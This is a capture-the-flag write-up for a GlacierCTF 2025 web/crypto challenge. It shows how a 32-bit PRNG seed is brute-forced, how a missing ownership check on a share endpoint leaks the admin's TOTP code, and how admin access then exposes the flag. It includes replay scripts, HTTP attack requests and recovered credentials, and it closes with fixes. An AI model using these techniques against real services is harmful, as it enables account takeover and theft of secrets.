# Write-up_GlacierCTF 2025 Crypto Secret Sharing Platfrom

## Overview

We are given a small Flask web application that lets users:

- Register / log in with email + password.
- Enroll HOTP/TOTP secrets.
- Enable 2FA using one of their secrets.
- Generate temporary share links for their secrets.
- Export all secrets as JSON.

The goal is to recover the flag stored on the server.

The core idea:

- The server uses a **weak custom PRNG** based on a 32‑bit seed.
- On startup, a background script creates an **admin account** and enrolls a TOTP secret derived from the **flag**.
- Due to a bug, any logged‑in user can generate a **share link** for **any** secret, including the admin’s flag secret.
- Using the PRNG weakness we can compute:
  - The **admin password**.
  - The **ID** of the secret holding the flag.
- Then we abuse the share bug to steal a valid **2FA code** for the admin, log in, export secrets, and decode the flag.

---

## Code Recon

Relevant files:

- `src/app.py`: Flask routes and bootstrap code.
- `src/models.py`: SQLAlchemy models and the custom PRNG.
- `src/admin.py`: Background bootstrap script that reads the flag and stores it as a TOTP secret.
- `Dockerfile` and `entrypoint.sh`: Show how the server is built and which environment variables are set.

### Custom PRNG (models.py)

In `src/models.py`:

```python
load_dotenv("/etc/environment", override=False)
seed = os.environ.get("SSP_RNG_SEED")

if seed is None:
    exit()
else:
    try:
        seed = int(seed)
    except ValueError:
        exit()


class TokenPRNG:
    def __init__(self, seed: bytes):
        if not isinstance(seed, (bytes, bytearray)) or len(seed) == 0:
            raise ValueError("seed must be non-empty bytes")
        self._key = bytes(seed)
        self._ctr = 0

    def _prf(self, nbytes: int) -> bytes:
        out = b""
        while len(out) < nbytes:
            self._ctr += 1
            mac = hmac.new(
                self._key, self._ctr.to_bytes(16, "big"), hashlib.sha256
            ).digest()
            out += mac

        return out[:nbytes]

    def token_urlsafe(self, nbytes: int = 32) -> str:
        raw = self._prf(nbytes)
        return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


# usage
gen = TokenPRNG(seed=seed.to_bytes(20))


def rand_pk():
    return int.from_bytes(gen._prf(8), "big") & ((1 << 63) - 1)
```

Key observations:

- `SSP_RNG_SEED` is a **32‑bit integer** (see Dockerfile below).
- It is turned into a 20‑byte key (`seed.to_bytes(20)`), so only the **last 4 bytes** carry randomness and the entropy is just **32 bits**.
- `_prf` is a counter‑mode PRF: for each call, it HMACs the 16‑byte counter with SHA‑256 and appends output.
- `gen` is **global** and used everywhere to generate:
  - Secret IDs (`rand_pk()`).
  - Share tokens (`gen.token_urlsafe(32)`).
  - API‑generated passwords (`/api/generate_password`).
  - The admin bootstrap password (`admin_password = gen.token_urlsafe(16)`).

From the Dockerfile:

```dockerfile
RUN echo "SSP_RNG_SEED='$(od -An -N4 -tu4 < /dev/urandom)'" >> /etc/environment
```

Important detail: this runs at **image build time**, not at container start.
So for all challenge instances built from this image, the seed is **fixed**.
We only need to brute‑force the seed **once**.

### Admin bootstrap & flag storage (app.py + admin.py)

At the end of `src/app.py`:

```python
def _run_bootstrap_once(script_rel="admin.py"):
    script_path = Path(__file__).resolve().parent / script_rel
    db = SessionLocal()
    admin_password = gen.token_urlsafe(16)
    admin_email = "admin@istra.tor"
    new_user = User(email=admin_email)
    new_user.set_password(password=admin_password)
    db.add(new_user)
    env = dict(os.environ)
    env.update(
        {
            "BOOTSTRAP_BASE": "http://127.0.0.1:1337",
            "BOOTSTRAP_EMAIL": admin_email,
            "BOOTSTRAP_PASSWORD": admin_password,
        }
    )

    subprocess.Popen(
        [sys.executable, str(script_path)],
        close_fds=True,
        env=env,
    )
```

This:

- Creates an `admin@istra.tor` user with a password drawn from the **same PRNG**.
- Spawns `admin.py` in a background process with that password in `BOOTSTRAP_PASSWORD`.

In `src/admin.py`:

```python
with open("../flag.txt", "rb") as f:
    flag = f.read().strip()
    b32 = base64.b32encode(flag).decode("ascii")
    r = enroll("Flag OTP", b32, "totp")

secrets = get_secrets()
if secrets:
    enable_2fa(secrets[0])

# Generate a new password using the API and change to it
new_password = generate_password()
if new_password:
    r = change_password(PASSWORD, new_password)
```

So bootstrap does:

1. Logs in as `admin@istra.tor`.
2. Reads `../flag.txt`.
3. Base32‑encodes the flag and enrolls a TOTP secret `"Flag OTP"` with **secret_key = base32(flag)**.
4. Enables 2FA using that secret.
5. Calls `/api/generate_password` (which uses `gen` again) and changes the admin password to a **new PRNG‑derived value**.

Conclusion: the flag is stored as a TOTP secret whose Base32 key is literally `base32(flag)`.
If we ever get `secret.secret_key` for `"Flag OTP"`, we can Base32‑decode it to obtain the flag.

### Share endpoint bug (app.py)

`/share` handler in `src/app.py`:

```python
db = SessionLocal()
try:
    secret = (
        db.query(Secret)
        .filter(
            Secret.id == secret_id,
        )
        .first()
    )

    if not secret:
        ...

    share_token = gen.token_urlsafe(32)
    expires_at = datetime.now(timezone.utc) + timedelta(hours=hours)

    share_link = ShareLink(
        secret_id=secret.id, share_token=share_token, expires_at=expires_at
    )
    db.add(share_link)
    db.commit()
    ...
```

Notice the missing check:

- It should filter by **both** `Secret.id == secret_id` and `Secret.user_id == current_user.id`.
- Instead it only checks the ID, so any logged‑in user who knows a secret ID can create a share link for **someone else’s secret**.

When viewing a share (`GET /share?token=...`):

```python
secret = share_link.secret

if secret.token_type == TokenType.TOTP:
    totp = pyotp.TOTP(secret.secret_key)
    token_value = totp.now()
...
return render_template(
    "view_shared.html",
    secret=secret,
    token_value=token_value,
    ...
)
```

And in `templates/view_shared.html` the `token_value` is rendered as a big `<h1>`:

```html
<h1 class="display-4 mb-0 font-monospace">{{ token_value }}</h1>
```

So a share link for a TOTP secret lets anyone see the **current 6‑digit TOTP code** for that secret.
For the admin’s `"Flag OTP"` secret, this is exactly the code required for 2FA.

### Secrets export (app.py)

`/export` route:

```python
user_secrets = db.query(Secret).filter(Secret.user_id == current_user.id).all()

export_data = {
    "user_email": current_user.email,
    "exported_at": datetime.now(timezone.utc).isoformat(),
    "secrets": [],
}

for secret in user_secrets:
    secret_data = {
        "name": secret.name,
        "secret_key": secret.secret_key,
        "type": secret.token_type,
        "created_at": secret.created_at.isoformat() if secret.created_at else None,
    }
    export_data["secrets"].append(secret_data)
```

The template has an option `"Export (without keys)"`, but the backend **always includes `secret_key`**.
So if we can log in as admin, `/export` gives us the Base32 key for `"Flag OTP"`, and therefore the flag.

---

## Attack Strategy

We need three things:

1. The **seed** used by the PRNG.
2. The **admin’s final password** (after `admin.py` changes it).
3. The **ID of the admin flag secret** so we can abuse `/share`.

### 1. Leak PRNG output as a normal user

For some instance, we:

1. Register an attacker account (`attacker@example.com`, arbitrary password).
2. Log in and enroll a TOTP secret (e.g. `"Attacker"` with some known Base32 key).
   - This causes a `Secret` row to be created and calls `rand_pk()`, which consumes 8 bytes from the PRNG to get the secret ID.
3. View `/secrets` and parse the HTML to extract our secret’s ID from:
   ```html
   <input type="hidden" name="secret_id" value="3512353279794587034">
   ```
4. Use the “Share” button for our own secret:
   - It sends an AJAX POST to `/share` with our secret ID and `hours`.
   - The JSON response includes `share_url` with a `token` parameter.
5. Base64‑decode the `token` from that URL:
   - This is exactly **one 32‑byte HMAC output** from the PRNG at a known counter.

Now we know:

- One 8‑byte chunk coming from some counter (for our secret ID).
- One 32‑byte HMAC output for some later counter (for the share token).

Because we have the source code, we can simulate the sequence of PRNG calls and map which counter values correspond to which outputs.

In one such instance we confirmed:

- Our attacker secret ID was derived from `_prf` at counter 11.
- The share token was the HMAC output at counter 12.

So for that run, we know:

> HMAC‑SHA256(key = seed.to_bytes(20), msg = 0x0000…000C) = observed_share_token_bytes  

with a 32‑bit unknown `seed`.

### 2. Brute‑force the 32‑bit seed offline

Since `SSP_RNG_SEED` is 32 bits and the PRNG construction is fully known, we can brute‑force `seed` offline.

Basic brute idea:

```c
for (uint32_t seed = 0; seed < 2^32; seed++) {
    key = seed.to_bytes(20, big-endian);      // last 4 bytes = seed
    mac = HMAC_SHA256(key, ctr=12);
    if (mac == observed_share_token_bytes) {
        check ctr=11 and see if it matches our secret_id;
        if so, we found the real seed;
    }
}
```

I implemented this in C using a public SHA‑256 implementation and a simple HMAC routine, parallelized with pthreads.
Because the Dockerfile sets the seed at image build time, the seed we recover is **reused by all instances** of the challenge.

Once the brute‑force finishes, we get:

```text
FOUND_SEED 4105293030 (0xf4b1cce6)
```

### 3. Reconstruct the PRNG sequence

With the seed known, we can faithfully reproduce all PRNG calls made from server startup.  
A small Python script:

```python
import hmac, hashlib, base64

class TokenPRNG:
    def __init__(self, seed: bytes):
        self._key = bytes(seed)
        self._ctr = 0
    def _prf(self, nbytes: int) -> bytes:
        out = b""
        while len(out) < nbytes:
            self._ctr += 1
            mac = hmac.new(self._key, self._ctr.to_bytes(16, "big"), hashlib.sha256).digest()
            out += mac
        return out[:nbytes]
    def token_urlsafe(self, nbytes: int = 32) -> str:
        raw = self._prf(nbytes)
        return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii"), raw

def rand_pk(gen):
    return int.from_bytes(gen._prf(8), "big") & ((1 << 63) - 1)

seed = 4105293030
key = seed.to_bytes(20, "big")
gen = TokenPRNG(key)

# 1. admin initial password
admin_init_pw, _ = gen.token_urlsafe(16)

# 2. admin flag secret ID
flag_secret_id = rand_pk(gen)

# 3. admin final password (from /api/generate_password)
admin_new_pw_full, _ = gen.token_urlsafe(256)
admin_pw = admin_new_pw_full[:32]

print("flag_secret_id =", flag_secret_id)
print("admin_pw =", admin_pw)
```

Running this gives:

- `flag_secret_id = 1883621791600913937`
- `admin_pw = VGzfzvSRYsz_yEgcwP4-FYVbLWrSEFMB`

These values are **fixed** for all challenge instances because the seed is fixed.

---

## Final Exploit (per instance)

Once we know the global seed (and therefore `flag_secret_id` and `admin_pw`), we can solve any new instance in seconds.

For each new instance:

1. **Get the instance URL**
   - Use `nc challs.glacierctf.com 13384`, press ENTER, note the URL:
     - e.g. `https://896c6fdeae15febb0482337162477235.secret-sharing-platform.web.glacierctf.com`.

2. **Register & log in as attacker**
   - Register: `attacker@example.com` / any password.
   - Log in normally (no 2FA).
   - This gives us a valid session cookie.

3. **Abuse `/share` to share the admin flag secret**
   - We already know `flag_secret_id = 1883621791600913937` from the PRNG replay.
   - As the attacker, send:
     ```http
     POST /share
     X-Requested-With: XMLHttpRequest
     Cookie: session=...

     secret_id=1883621791600913937&hours=24
     ```
   - The server responds with JSON:
     ```json
     {
       "success": true,
       "share_url": "http://.../share?token=... ",
       "expires_at": "..."
     }
     ```
   - This works because `/share` never checks `secret.user_id == current_user.id`.

4. **Steal the admin’s TOTP code**
   - Visit the returned `share_url` (as attacker):
     - `GET /share?token=...`
   - The `view_shared.html` template shows the current TOTP code:
     ```html
     <h1 class="display-4 mb-0 font-monospace">918537</h1>
     ```
   - Extract that 6‑digit code (e.g. `918537`).  
     This is exactly `pyotp.TOTP(secret_key).now()` for the admin’s `"Flag OTP"` secret, i.e. the admin’s 2FA code at the current time.

5. **Log in as admin with 2FA**
   - We know:
     - `admin_email = admin@istra.tor`
     - `admin_pw = VGzfzvSRYsz_yEgcwP4-FYVbLWrSEFMB`
     - `otp_code = <stolen TOTP from the share page>`
   - Send:
     ```http
     POST /login

     email=admin@istra.tor&
     password=VGzfzvSRYsz_yEgcwP4-FYVbLWrSEFMB&
     otp_code=918537
     ```
   - The login succeeds and our session now belongs to `admin@istra.tor`.

6. **Export secrets & recover the flag**
   - As admin, call:
     ```http
     GET /export?include_keys=true
     Cookie: session=...
     ```
   - Response is JSON like:
     ```json
     {
       "user_email": "admin@istra.tor",
       "secrets": [
         {
           "name": "Flag OTP",
           "secret_key": "M5RXIZT3KNKHEM26NVPSI2DVMZTDCZK7JUZXEZZTL4SHA7BRMMZV64RRNY2TGXZUNZSC2URTOAZTI5D5",
           "type": "totp",
           "created_at": "..."
         }
       ]
     }
     ```
   - Take `secret_key` for `"Flag OTP"` and Base32‑decode it:

     ```python
     import base64
     b32 = "M5RXIZT3KNKHEM26NVPSI2DVMZTDCZK7JUZXEZZTL4SHA7BRMMZV64RRNY2TGXZUNZSC2URTOAZTI5D5"
     flag = base64.b32decode(b32).decode("ascii")
     print(flag)
     ```

   - Output:

     ```text
     gctf{STr3^m_$huff1e_M3rg3_$p|1c3_r1n53_4nd-R3p34t}
     ```

   - That is the flag.

---

## Root Causes & Takeaways

1. **Weak PRNG design**
   - Using a 32‑bit seed to derive a long‑term cryptographic key is insecure: it is brute‑forceable.
   - Deriving multiple security‑critical values (passwords, IDs, tokens) from a single global PRNG amplifies the impact.
   - Proper fix: use `os.urandom()` / `secrets` module to generate independent high‑entropy values for each purpose.

2. **Lack of authorization checks on `/share`**
   - The `share` endpoint only checks `Secret.id` and not `Secret.user_id`.
   - This lets any user create share links for secrets they do not own.
   - Proper fix: always enforce ownership:
     ```python
     .filter(Secret.id == secret_id, Secret.user_id == current_user.id)
     ```

3. **Over‑generous export**
   - `/export` includes `secret_key` even when the UI says “Export (without keys)”.
   - Combined with an account takeover, this directly leaks all TOTP/HOTP seeds.
   - Proper fix: have two separate endpoints / code paths, and never include `secret_key` in the “no keys” export.

4. **Bootstrap script hard‑wires sensitive flows**
   - Reading the flag from disk and storing it as a secret in the database is fine for a challenge, but in real systems, you must be very careful when any script reads secrets and then interacts with a web interface.

Overall, the challenge nicely combines:

- A cryptographic design flaw (short PRNG seed + global usage).
- A classic authorization bug (ID‑based access without user check).
- A “helpful” export feature that leaks too much data.

By leveraging all three, we can escalate from a normal user to full admin, and then to reading the flag.
